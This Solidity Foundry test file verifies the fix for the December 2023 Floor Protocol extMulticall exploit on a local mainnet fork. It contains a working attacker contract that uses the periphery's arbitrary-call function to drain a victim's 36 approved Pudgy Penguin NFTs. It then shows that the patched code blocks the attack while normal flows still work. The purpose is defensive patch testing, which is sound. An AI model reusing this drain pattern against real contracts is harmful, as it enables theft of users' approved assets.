// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Floor Protocol (Flooring Lab) extMulticall exploit (Dec 2023).
//
// The fix (patch/fix.diff) is the one Flooring Lab deployed 382 blocks after the attack tx
// (implementation 0x2e43130b…, verified on Etherscan): extMulticall() and its helper
// multicall2() are deleted from src/Multicall.sol, and extMulticall() from
// src/interface/IMulticall.sol. Nothing else changes. The patched runtime in
// patch/runtime/<address>.hex is the patched FlooringPeriphery source compiled with the
// on-chain contract's exact settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. The periphery proxy 0x49AD262C… delegatecalls into it.
//
// Run: _shared/run_poc.sh 2023-12-FloorProtocol_exp --match-path test/FloorProtocol_patch.sol -vv

interface IPPG {
    function balanceOf(address owner) external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
    function tokenOfOwnerByIndex(address owner, uint256 index) external view returns (uint256);
    function isApprovedForAll(address owner, address operator) external view returns (bool);
    function safeTransferFrom(address from, address to, uint256 tokenId) external;
    function transferFrom(address from, address to, uint256 tokenId) external;
}

interface IPeriphery {
    struct CallData {
        address target;
        bytes callData;
    }

    struct ExactInputParams {
        bytes path;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
    }

    function extMulticall(CallData[] memory calls) external returns (bytes[] memory);
    function multicall(bytes[] calldata data) external returns (bytes[] memory results);
    function fragmentAndSell(address collection, uint256[] calldata tokenIds, bool unwrapWETH, ExactInputParams memory swapParam)
        external
        payable
        returns (uint256 swapOut);
    function uniswapRouter() external view returns (address);
    function WETH9() external view returns (address);
    function _flooring() external view returns (address);
}

IPPG constant PPG = IPPG(0xBd3531dA5CF5857e7CfAA92426877b022e612cf8);
IPeriphery constant PERIPHERY = IPeriphery(0x49AD262C49C7aA708Cc2DF262eD53B64A17Dd5EE); // ERC1967 proxy
address constant IMPLEMENTATION = 0xc538D17A6aAcC5271be5f51b891e2E92C8187edd; // FlooringPeriphery
address constant VICTIM = 0xe5442aE87E0fEf3F7cc43E507adF786c311a0529;

/// The DeFiHackLabs attack from test/FloorProtocol_exp.sol (testExploit), moved into its
/// own contract so it can run against both versions.
contract FloorAttacker {
    function run() external {
        uint256 n = PPG.balanceOf(VICTIM);
        IPeriphery.CallData[] memory calls = new IPeriphery.CallData[](n);
        for (uint256 i; i < n; ++i) {
            uint256 id = PPG.tokenOfOwnerByIndex(VICTIM, i);
            bytes memory data =
                abi.encodeWithSignature("safeTransferFrom(address,address,uint256)", VICTIM, address(this), id);
            calls[i] = IPeriphery.CallData({target: address(PPG), callData: data});
        }
        PERIPHERY.extMulticall(calls);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

// ---- Minimal stand-ins for the Flooring core and the Uniswap V3 router -------------------
// The offline fork snapshot only holds the accounts the exploit touched, so the honest
// fragmentAndSell() flow runs against small stand-ins etched at the periphery's real
// _flooring and uniswapRouter addresses. The periphery code under test is the real one.

contract MockFragmentToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (msg.sender != from) {
            uint256 a = allowance[from][msg.sender];
            if (a != type(uint256).max) allowance[from][msg.sender] = a - amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockFlooring {
    MockFragmentToken public immutable fragment;

    constructor(MockFragmentToken f) {
        fragment = f;
    }

    // fragmentTokenOf(collection) reads collectionStates[collection].floorToken (slot 0 of the struct)
    function extsload(bytes32) external view returns (bytes32) {
        return bytes32(uint256(uint160(address(fragment))));
    }

    // Takes the NFTs from the caller (the periphery, which approved this contract) and mints
    // FLOOR_TOKEN_AMOUNT fragment tokens per NFT to the user.
    function fragmentNFTs(address collection, uint256[] memory nftIds, address onBehalfOf) external {
        for (uint256 i; i < nftIds.length; ++i) {
            IPPG(collection).transferFrom(msg.sender, address(this), nftIds[i]);
        }
        fragment.mint(onBehalfOf, nftIds.length * 1_000_000 ether);
    }
}

contract MockRouter {
    // Pulls amountIn of the first token in the path from the caller and reports it as the output.
    function exactInput(IPeriphery.ExactInputParams calldata p) external payable returns (uint256) {
        address tokenIn = address(bytes20(p.path[:20]));
        MockFragmentToken(tokenIn).transferFrom(msg.sender, address(this), p.amountIn);
        return p.amountIn;
    }
}

contract FloorProtocolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc538d17a6aacc5271be5f51b891e2e92c8187edd.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_802_287);
        vm.label(address(PPG), "PPG");
        vm.label(address(PERIPHERY), "FlooringPeriphery proxy");
        vm.label(IMPLEMENTATION, "FlooringPeriphery impl");
        vm.label(VICTIM, "victim");
    }

    function _applyPatch() internal {
        vm.etch(IMPLEMENTATION, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original implementation one extMulticall moves all 36 of the
    /// victim's Pudgy Penguins to the attacker.
    function test_vulnerable_extMulticallDrainsApprovedNFTs() public {
        assertEq(PPG.balanceOf(VICTIM), 36);
        assertTrue(PPG.isApprovedForAll(VICTIM, address(PERIPHERY)));
        FloorAttacker attacker = new FloorAttacker();
        attacker.run();
        emit log_named_uint("vulnerable: victim PPG after", PPG.balanceOf(VICTIM));
        emit log_named_uint("vulnerable: attacker PPG after", PPG.balanceOf(address(attacker)));
        assertEq(PPG.balanceOf(VICTIM), 0, "victim drained");
        assertEq(PPG.balanceOf(address(attacker)), 36, "attacker holds all 36");
    }

    /// Patched: the same attack reverts (no extMulticall any more) and the victim keeps
    /// all 36 NFTs, even though the approval to the periphery is still in place.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 firstId = PPG.tokenOfOwnerByIndex(VICTIM, 0);
        FloorAttacker attacker = new FloorAttacker();
        vm.expectRevert(bytes(""));
        attacker.run();
        emit log_named_uint("patched: victim PPG after", PPG.balanceOf(VICTIM));
        emit log_named_uint("patched: attacker PPG after", PPG.balanceOf(address(attacker)));
        assertEq(PPG.balanceOf(VICTIM), 36, "victim keeps all 36");
        assertEq(PPG.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(PPG.ownerOf(firstId), VICTIM);
        assertTrue(PPG.isApprovedForAll(VICTIM, address(PERIPHERY)), "approval untouched");
    }

    /// The patched periphery still serves the user flow that the approval is for:
    /// fragmentAndSell() pulls the user's own NFT with that approval, fragments it and
    /// swaps the fragment tokens.
    function test_patched_fragmentAndSellStillWorks() public {
        _applyPatch();
        MockFragmentToken fragment = new MockFragmentToken();
        address flooring = PERIPHERY._flooring();
        address router = PERIPHERY.uniswapRouter();
        vm.etch(flooring, address(new MockFlooring(fragment)).code);
        vm.etch(router, address(new MockRouter()).code);

        uint256 id = PPG.tokenOfOwnerByIndex(VICTIM, 0);
        uint256[] memory ids = new uint256[](1);
        ids[0] = id;
        IPeriphery.ExactInputParams memory swap = IPeriphery.ExactInputParams({
            path: abi.encodePacked(address(fragment), uint24(3000), PERIPHERY.WETH9()),
            recipient: VICTIM,
            deadline: block.timestamp,
            amountIn: 1_000_000 ether,
            amountOutMinimum: 0
        });

        vm.startPrank(VICTIM);
        fragment.approve(address(PERIPHERY), type(uint256).max);
        uint256 out = PERIPHERY.fragmentAndSell(address(PPG), ids, false, swap);
        vm.stopPrank();

        assertEq(PPG.ownerOf(id), flooring, "NFT moved into Flooring via the user's approval");
        assertEq(PPG.balanceOf(VICTIM), 35);
        assertEq(fragment.balanceOf(router), 1_000_000 ether, "fragment tokens swapped");
        assertEq(out, 1_000_000 ether);
    }

    /// The periphery's own batching entry point, multicall(bytes[]) (delegatecall to self),
    /// is kept and still works.
    function test_patched_multicallStillWorks() public {
        _applyPatch();
        bytes[] memory data = new bytes[](2);
        data[0] = abi.encodeCall(IPeriphery.uniswapRouter, ());
        data[1] = abi.encodeCall(IPeriphery.WETH9, ());
        bytes[] memory res = PERIPHERY.multicall(data);
        assertEq(abi.decode(res[0], (address)), PERIPHERY.uniswapRouter());
        assertEq(abi.decode(res[1], (address)), 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    }
}
